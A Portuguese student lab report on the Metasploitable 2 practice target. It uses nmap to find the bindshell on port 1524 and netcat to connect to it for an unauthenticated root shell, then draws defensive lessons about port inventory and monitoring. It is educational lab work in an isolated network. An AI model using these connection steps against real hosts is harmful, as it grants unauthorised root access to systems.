# Relatório de Estudo — Exercício 6 (Ciclo 2): bindshell na porta 1524

**Autor:** Pedro Nunes — estudante de cibersegurança (3º semestre), Bacabal-MA
**Data da prática:** 15/12/2026
**Ambiente:** laboratório isolado em rede interna do VirtualBox — Kali Linux do autor em 10.10.10.101, alvo Metasploitable 2 em 10.10.10.100
**Regra do lab:** prática em laboratório isolado. Fora de laboratório, acesso assim só com autorização por escrito e escopo fechado.

## Objetivo

Abrir o Ciclo 2 do Metasploitable 2 pela porta 1524, vista no scan do Exercício 1 como `1524/tcp open ingreslock`. Diferente dos Exercícios 2 e 3, em que uma falha num serviço legítimo (FTP, Samba) foi explorada para ganhar shell, aqui a porta já é um shell aberto esperando conexão: bindshell.

## Passo 1 — Confirmar a porta

```
nmap -sV -p 1524 10.10.10.100
```

Resultado:

```
PORT     STATE SERVICE   VERSION
1524/tcp open  bindshell Metasploitable root shell
```

O próprio Nmap nomeia o serviço: bindshell, shell root. Não é um serviço disfarçado; é uma porta que anuncia o que é para quem varre a rede.

## Passo 2 — Conectar

```
nc -v 10.10.10.100 1524
```

Resultado: conexão aberta (`1524 (ingreslock) open`) e prompt direto:

```
root@metasploitable:/#
```

Sem login, sem senha, sem exploit, sem força bruta.

## Passo 3 — Prova de acesso

```
whoami    -> root
id        -> uid=0(root) gid=0(root) groups=0(root)
hostname  -> metasploitable
```

Saída limpa com `exit`. A porta continua aberta depois da desconexão, esperando a próxima conexão — esse é o problema dela.

## Leitura do exercício

| Exercício | Caminho até root | O que a defesa corrige |
|---|---|---|
| 2 — vsftpd 2.3.4 | Backdoor em serviço legítimo | Atualizar/remover serviço vulnerável |
| 3 — Samba 3.0.20 | Falha de execução de comando | Atualizar e restringir compartilhamento |
| 6 — porta 1524 | Shell já aberto, sem autenticação | Inventário de portas, fechar o que não tem dono, alertar porta nova |

Num sistema real, uma porta assim é sinal de porta dos fundos plantada por um invasor para voltar depois, ou de software instalado sem controle. Nenhuma senha forte resolve: não há senha. A defesa é saber quais portas estão abertas, por quê, e detectar quando uma nova aparece — o scan de reconhecimento do Exercício 1 virando rotina de monitoramento (Blue Team).

## O que este exercício provou

1. Nem todo acesso root vem de exploração; às vezes a porta já está aberta.
2. Varredura de portas com identificação de serviço (`-sV`) revela o bindshell pelo nome.
3. Inventário e monitoramento de portas são controle defensivo básico e barato.

## Próximo exercício do Ciclo 2

Exercício 7 — Tomcat na porta 8180: login fraco/padrão no gerenciador, conectando com o lab Hydra de força bruta em formulário.
